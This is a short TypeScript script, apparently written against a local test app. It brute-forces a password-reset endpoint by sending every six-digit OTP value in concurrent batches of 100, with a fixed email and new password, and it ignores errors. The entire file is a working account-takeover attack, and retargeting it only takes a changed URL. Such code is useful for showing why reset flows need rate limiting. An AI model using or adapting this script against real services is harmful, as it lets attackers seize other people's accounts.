const axios = require('axios');

async function sendRequest(otp: string){
    let data = JSON.stringify({
        "email": "fobo@gmail.com",
        "otp": otp,
        "newPassword": "dods"
      });
      
      let config = {
        method: 'post',
        maxBodyLength: Infinity,
        url: 'http://localhost:3000/reset-password',
        headers: { 
          'Content-Type': 'application/json'
        },
        data : data
      };
      try{

          await axios.request(config)
      }catch(e){
        
      }
      
}


const main = async() => {

    for(let i = 0; i<= 999999; i+=100){
    
        const p = []
        console.log(i)
        for(let j = 0; j<100; j++){
            p.push(sendRequest((i+j).toString()))
        }
        await Promise.all(p)
    
    }
}

main()